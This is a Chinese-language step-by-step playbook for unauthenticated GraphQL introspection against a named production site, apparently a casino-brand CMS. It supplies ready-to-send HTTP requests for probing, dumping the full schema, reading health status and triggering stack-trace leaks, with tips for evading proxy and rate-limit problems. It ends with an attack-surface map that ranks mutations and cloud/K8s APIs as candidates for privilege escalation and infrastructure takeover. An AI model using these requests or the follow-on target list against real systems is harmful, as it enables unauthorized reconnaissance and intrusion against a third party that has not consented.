# /graphql 未授权 GraphQL introspection 复现手册（Express + Apollo Server）

## 前置条件
- 可直连目标 443（HTTPS/HTTP2）；**无需任何账号/令牌/Cookie**。
- 本环境代理池故障时需绕过代理直连：`env -u http_proxy -u https_proxy -u all_proxy curl ...`（或 curl --noproxy '*'），否则代理 502 会污染判定。
- 指纹：响应头 `x-powered-by: Express`、`access-control-allow-origin: *`、`ratelimit: "200-in-5min"`（限流配额 200 请求/5 分钟，大批量枚举注意配额）。
- 本例目标：https://luxiprize.net/graphql（换目标时改 Host 与 URL）。

## 步骤 1：探活（匿名 GraphQL 可达）
```
POST /graphql HTTP/2
Host: luxiprize.net
Content-Type: application/json

{"query":"{__typename}"}
```
判据：HTTP 200 且返回 `{"data":{"__typename":"Query"}}` ⇒ 端点匿名可执行。

## 步骤 2：未授权全量 introspection（核心）
```
POST /graphql HTTP/2
Host: luxiprize.net
Content-Type: application/json

{"query":"query IntrospectionQuery { __schema { queryType { name } mutationType { name } types { name kind fields { name args { name type { name kind ofType { name kind } } } type { name kind ofType { name kind } } } } } }"}
```
判据：200 且 JSON 含 `"queryType":{"name":"Query"}`、`"mutationType":{"name":"Mutation"}`。
本靶实测响应 193004 字节：Query 159 fields / Mutation 175 fields，含
registerUser/login/getToken、createSite/updateSite/createOrder、s3ListObjects、k8sApiNodeGet、digitalOceanAPIGet 等 ⇒ 整片 casino 品牌站群 CMS 的全部接口与参数结构泄露。
落盘建议：`-o schema.json`，之后用 jq 按字段/参数名检索攻击面。

## 步骤 3：health 字段匿名读取（依赖存活与技术栈）
```
POST /graphql HTTP/2
Host: luxiprize.net
Content-Type: application/json

{"query":"{ health }"}
```
判据：200 `{"data":{"health":{"redis":"PONG","sequelize":[{"result":3}]}}}` ⇒ 匿名读出 Redis 与 Sequelize(DB) 存活状态，佐证 Redis + Sequelize（Postgres/MySQL 系）技术栈。

## 步骤 4：阴性对照 + 堆栈泄露
```
POST /graphql HTTP/2
Host: luxiprize.net
Content-Type: application/json

{"query":"{ allUsers(limit:3) { username roles } }"}
```
判据：`errors[0].message="Must have user,agency permissions to view this field"`、`extensions.code=FORBIDDEN` ⇒ 敏感字段有权限指令保护（阴性对照：并非端点完全裸奔，而是指令鉴权只挂在敏感字段上）。
同时 `extensions.stacktrace` 回传完整堆栈，泄露容器路径 `file:///usr/src/app/lib/directive.js` 与 `file:///usr/src/app/node_modules/@apollo/server/...` ⇒ 容器内目录结构/自研鉴权指令实现路径泄露。

## 判据汇总（任一成立即记 info-leak）
1. 匿名 introspection 返回非空 __schema（Query/Mutation fields 数 > 0）；
2. health 匿名返回依赖存活信息；
3. FORBIDDEN 错误回传 extensions.stacktrace 泄露容器路径。

## 失败常见原因
- 返回 `"introspection is disabled"` 或 4xx：introspection 被关（Apollo 生产建议默认关闭），本条不适用；可转试 GraphiQL 端点、字段建议（field suggestion）报错回显枚举 schema。
- 全端点 401/403：网关层有认证，先解决凭证问题。
- 无响应/超时：检查代理污染（--noproxy / env -u）与限流（ratelimit 头 200-in-5min，超配额等 5 分钟再试）。

## 情报价值（后续攻击面地图）
全量 schema 是后续认证缺陷/越权探测的总地图：
- registerUser / login / getToken ⇒ 注册登录逻辑，批量注册、弱校验候选；
- createSite / createOrder ⇒ 站群 CMS 站点/订单创建，水平越权候选；
- s3ListObjects ⇒ S3 对象列举，未授权对象读取候选；
- k8sApiNodeGet / digitalOceanAPIGet ⇒ 云/K8s 管理接口，若鉴权缺失即基础设施接管候选。
配合步骤 4（仅敏感字段挂 user/agency 权限指令）逐字段做未授权/越权探测，效率远高于盲测。
